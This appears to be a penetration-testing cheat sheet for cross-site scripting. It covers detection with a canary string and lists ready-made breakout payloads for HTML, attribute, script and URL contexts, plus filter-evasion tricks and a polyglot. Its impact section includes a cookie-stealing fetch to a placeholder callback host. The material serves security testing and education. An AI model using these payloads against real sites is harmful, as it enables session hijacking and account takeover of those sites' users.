# Cross-Site Scripting (XSS) — reflected, stored, DOM

## Detect
- Inject a unique canary `zqx123` into every parameter and header (Referer, User-Agent, X-Forwarded-For) and see where it reflects — then check the CONTEXT: HTML text, attribute value, inside a `<script>`, in a URL, in an event handler.
- If the canary reflects unencoded, escalate to a context-appropriate breakout. If it is HTML-encoded (`&lt;`) it is likely safe in HTML context but may still fire in a JS/attribute/URL context.
- DOM XSS: the payload never reaches the server — data flows from a SOURCE (`location.hash/search`, `document.referrer`, `postMessage`, `localStorage`) to a SINK (`innerHTML`, `document.write`, `eval`, `setTimeout(str)`, `$(...)`, `element.src`). Grep the JS for sink+source pairs; confirm with a real browser (console canary via `onerror`/`ontoggle`).

## Exploit (context breakout)
- HTML text: `<script>alert(1)</script>`, `<img src=x onerror=alert(1)>`, `<svg onload=alert(1)>`, `<details open ontoggle=alert(1)>`.
- Attribute: break out `"><img src=x onerror=alert(1)>`; if only inside quotes and `<>` filtered, use an event: `" onmouseover=alert(1) x="`.
- Inside `<script>`: `';alert(1);//` or `</script><img src=x onerror=alert(1)>`.
- JS template / href: `javascript:alert(1)`; `${alert(1)}` in template literals.
- Filter-restricted: no parentheses -> `alert`\``1`\`` `` or `onerror=alert;throw 1`; no spaces -> `/` or `%09/%0a`; polyglot: `javascript:/*--></title></style></textarea></script></xmp><svg/onload='+/"/+/onmouseover=1/+/[*/[]/+alert(1)//'>`.

## Impact / proof
- Steal session: `fetch('//OAST/?c='+document.cookie)`; or force an action (CSRF via XSS). For stored XSS, the payload persists and hits every viewer — highest severity.

## Verify
- Reflected/stored: canary executes in a real headless browser (console log or a callback to an OAST server). DOM: navigate the crafted URL and confirm the sink executed.
